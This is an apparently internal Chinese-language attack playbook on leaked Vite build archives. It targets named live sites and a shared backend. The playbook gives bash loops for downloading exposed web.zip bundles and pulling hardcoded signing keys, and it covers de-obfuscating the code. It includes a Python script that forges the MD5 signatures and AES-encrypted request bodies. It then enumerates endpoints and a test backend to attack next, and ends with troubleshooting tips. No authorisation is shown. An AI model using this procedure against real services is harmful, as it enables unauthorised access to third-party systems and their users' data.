# Vite SPA 构建包 web.zip 未授权下载 + 前端明文签名密钥 → 可伪造后端合法请求（多部署版）

> 素材来源：task#34 finding 1569（semiao.app 根目录）与 finding 1573（ggjs.nhgucj.cn 的 /sm、/gm 品牌子目录），均 verified。
> 凭据类常量（signKey / sessionId）在本条目中已脱敏，复用时按第 3 步现场提取。
> 同一运营方的不同品牌/子域共用一套前端框架与后端（api1.hdgpjs.cn），命中一个部署即可横向复制手法。

## 0. 前置条件

- HTTPS(443) 可达目标静态站；无需账号、Cookie、Token。
- 本机有 TUN / fake-IP / 全局代理时，所有 curl 必须加 `--noproxy '*'`（python 用 `trust_env=False`），
  否则会命中代理拦截页，造成「200 但是垃圾内容」的假判。
- 目标为 Vite/Vue 类 SPA：首页 HTML 很薄，`<script type="module" src="/assets/<hash>.js">` 或
  `<script src="/<brand>/assets/<hash>.js">`。

## 1. 找泄露面：整站构建包 / 品牌子目录构建包

先量首页大小作为 ffuf 的 `-fs` 过滤值：

```bash
UA='Mozilla/5.0'
curl -sk --noproxy '*' -A "$UA" https://<HOST>/ -o index.html -w '%{http_code} %{size_download}\n'
```

再逐个探常见构建/备份产物名，**根目录与每个品牌子目录都要探**：

```bash
for base in '' /sm/ /gm/ /assets/ /dist/ /static/; do
  for f in web.zip www.zip dist.zip build.zip source.zip site.zip web.rar web.tar.gz; do
    curl -sk --noproxy '*' -A "$UA" -o /dev/null \
         -w "%{http_code} %{size_download} %{content_type}  $base$f\n" \
         "https://<HOST>$base$f"
  done
done
```

判据：`200 / 长度远大于首页 / application/zip`。

实测三条（同一运营方，同一手法）：

| 入口 | 响应 | 解包条目 |
|---|---|---|
| `https://semiao.app/web.zip` | 200 / 351309B / application/zip | 42（index.html + assets/*.js） |
| `https://ggjs.nhgucj.cn/sm/web.zip` | 200 / 3653722B | 305（index.html + 228 个 .js） |
| `https://ggjs.nhgucj.cn/gm/web.zip` | 200 / 2769337B | 190（index.html + 190 个 .js） |

负向对照（说明是「特定打包文件可直取」而不是目录浏览）：
`/sm/assets/` → 403、`/sm/.git/config` → 404、根 `/web.zip` → 404。
**子目录列举 403、根目录同名文件 404，都不代表没有子目录整包泄露。**

下载并确认包内结构（必须同时含 index.html 与 assets/，否则不算完整源码泄露）：

```bash
curl -sk --noproxy '*' -A "$UA" -o sm_web.zip \
     https://<HOST>/sm/web.zip -w '%{http_code} %{size_download}\n'
python3 - <<'PY'
import zipfile
z = zipfile.ZipFile('sm_web.zip')
n = z.namelist()
print(len(n), 'entries')
print([x for x in n if x.endswith('index.html')][:3])
print([x for x in n if '/assets/' in x or x.startswith('assets/')][:10])
PY
```

Windows 执行机可用 PowerShell：
`Expand-Archive -Path sm_web.zip -DestinationPath sm_web -Force`

## 2. 从 core / 主 chunk 提取后端地址与硬编码常量

先把首页引用的真实 bundle 路径取出来（hash 每次构建都变，不要复用旧值）：

```bash
grep -oE 'src="[^"]+\.js"' index.html
curl -sk --noproxy '*' -A "$UA" -o bundle.js https://<HOST>/assets/<hash>.js
grep -oE '(hostProd|hostDev|signKey|bundleId|brandId|projectId|sessionId|userId|deviceId|version)[^,}]{0,100}' bundle.js
```

本例提取到的配置形状（敏感值已脱敏）：

```js
// semiao.app 根目录部署
{
  hostDev:  "https://api1.hdgpjs.cn",
  hostProd: "https://api1.hdgpjs.cn",
  isDev: false,
  signKey:  "<REDACTED>",          // 16 字符，API 签名共享密钥
  bundleId: "com.publish.dyurl",
  version:  "1.0.0",
  encrypt:  true,
  userId:   "<默认身份>",
  deviceId: "<默认设备>",
  // 请求头另带固定 sessionId: <REDACTED>
}

// ggjs.nhgucj.cn /sm 部署（core-Cex92o26.js）
{
  hostProd:  "https://api1.hdgpjs.cn",
  hostDev:   "http://test.ht.bonus108.com",   // 测试后端也被打进前端
  signKey:   "<REDACTED>",
  bundleId:  "com.vuedy.web",
  projectId: 2,
  version:   "2.1.0",
  brandId:   "semiao",
  userId:    "<默认身份>",
  deviceId:  "H5-init-device-id-0000"
}
```

要点：
- `signKey` 是服务端与客户端共享的密钥，出现在前端 = 任何访问者都能离线算出合法签名。
- `bundleId`、`brandId`、`userId`、`deviceId` 属于客户端自报身份，可按需替换。
- 同一运营方多部署可能用**不同** bundleId/version，但**同一个后端域名与签名体系**；
  换目标时以现场 bundle 为准，不要复用上一台的常量。

### 2.1 chunk 被字符串数组混淆时（本例 core chunk）

minify + obfuscator.io 风格字符串数组，直接 grep 不到明文。做法：把 chunk 丢进 node 的 `vm`，
调用其字符串解混淆函数还原后再 grep，或直接对配置对象下标取值。要点是把 chunk 当纯数据执行、
注入最小 `window/document/location` 桩，**不要联网**。还原后即可拿到上面那份配置对象 `be`。

## 3. 复现签名与请求体加密（照抄 bundle 里的公式）

从 bundle 中定位到的实现（minify 前的等价形式）：

```js
// t = 当前时间戳字符串（通常 13 位毫秒）
// AES-128-CBC 的 key / iv 全部由公开常量派生
const key = signKey.slice(0, 4) + bundleId.slice(0, 6) + t.slice(-6);     // 4+6+6 = 16B
const iv  = deviceId.slice(0, 6) + signKey.slice(-4) + bundleId.slice(-6); // 6+4+6 = 16B

// sign = MD5(按 key 升序拼接的「参数值」 + signKey + t)，转大写
const sign = MD5(sortedParamValues.join('') + signKey + t).toUpperCase();
```

具体字段名/顺序以现场 bundle 为准：不同 bundleId 的部署派生参数可能不同，
**先抓一次真实请求与实现逐行对照，再改脚本**。

Python 等价实现（`pip install pycryptodome`）：

```python
import hashlib, json, base64
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

SIGN_KEY = "<从 bundle 现场提取>"      # 16 chars
BUNDLE   = "com.vuedy.web"
DEVICE   = "H5-init-device-id-0000"

def sign(params: dict, t: str) -> str:
    raw = "".join(str(params[k]) for k in sorted(params)) + SIGN_KEY + t
    return hashlib.md5(raw.encode()).hexdigest().upper()

def encrypt(plain: str, t: str) -> str:
    key = (SIGN_KEY[:4] + BUNDLE[:6] + t[-6:]).encode()
    iv  = (DEVICE[:6] + SIGN_KEY[-4:] + BUNDLE[-6:]).encode()
    return base64.b64encode(
        AES.new(key, AES.MODE_CBC, iv).encrypt(pad(plain.encode(), 16))
    ).decode()

t = "1700000000000"
body = json.dumps({"page": 1}, separators=(",", ":"))
print({"t": t, "sign": sign({"page": 1}, t), "data": encrypt(body, t)})
```

请求头按 bundle 里的写法带上身份字段，例如：
`Content-Type: application/json` / `userId` / `sessionId` / `X-Sign` / `X-T`
（头名以现场为准，先抓真实请求对照）。

## 4. 盘点包内接口面：决定下一步打哪里

从解包的全部 chunk 中正则提取接口路径字面量，例如按部署前缀：

```bash
grep -rhoE '"/dy-svr/[A-Za-z0-9_/\-]+' sm_web/assets/ | sort -u
```

实测（/sm 包，228 个 chunk）：65 条 `/dy-svr/*` 接口，集中在
`content / content2 / book / comic / users / wallet` 与 `jumpUrls`；
**无 admin / manage / upload / console / swagger / actuator 路径**。
结论：该静态线上不存在可直接拿后台/上传的入口，攻击面必须回到
共享后端 `api1.hdgpjs.cn` 的接口鉴权与业务逻辑（用第 3 步的签名复现去打）。
同时 `hostDev=http://test.ht.bonus108.com` 这类测试后端若公网可达，优先级高于生产域（弱鉴权/调试接口）。

## 5. 确认后端存活

```bash
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null https://api1.hdgpjs.cn/
# 本例：403 Forbidden，Server: nginx/1.20.1，X-Nws-Log-Uuid: ...
```

403 由 CDN/WAF 返回，只说明域名解析、TLS、回源链路都通；不代表接口不可达。
接口路径从 bundle 的 `baseURL`/`url:` 常量或抓包流量里取，别对根路径下结论。

## 6. 判据汇总

| 步骤 | 成立条件 | 反证 |
|---|---|---|
| 构建包 | 200 + zip + 长度远大于首页 + 含 index.html 与 assets/ | 403/404，或包内无前端产物 |
| bundle 常量 | grep/解混淆出 signKey/bundleId/hostProd 与 sign 实现 | 常量运行时下发 / 混淆后不可读（转 KB 165 字符串数组还原） |
| 后端存活 | 任意 HTTP 响应（含 403）且 Server 头正常 | DNS 不解析 / TLS 失败 / 长期无响应 |
| 可伪造 | 自算 sign+AES 后后端返回业务 JSON 而非签名错误 | 恒定「签名错误/未登录」→ 另有账号态或密钥已轮换 |

## 7. 常见失败原因

- 只探了根 `/web.zip`：必须按品牌码/子目录再探一遍（本次 `/sm`、`/gm` 都是独立整包）。
- 打包产物不叫 web.zip：换 www.zip/dist.zip/build.zip/source.zip/site.zip、`.rar`、`.tar.gz`，或 dirsearch/ffuf 全字典。
- zip 加密（ZipCrypto / AES）：走 KB 671 的路子，从同产品客户端或更新包里找口令。
- bundle 混淆：`obfuscator.io` 字符串数组还原见 KB 165；Next.js sourcemap 见 KB 828。
- 代理/TUN 干扰：`--noproxy '*'` / `trust_env=False`，必要时 `-k`。
- 时间戳参与签名：`t` 必须是服务端允许的时间窗（一般 ±5min），且参与 AES key 派生，两处要用同一个 `t`。
- 签名后仍 401：说明服务端还有账号态校验（sessionId 固定常量可能已被吊销），需结合真实登录态再试。
- 换品牌/换子域后沿用旧常量：bundleId/version/默认身份可能不同，AES key/IV 派生随之变化。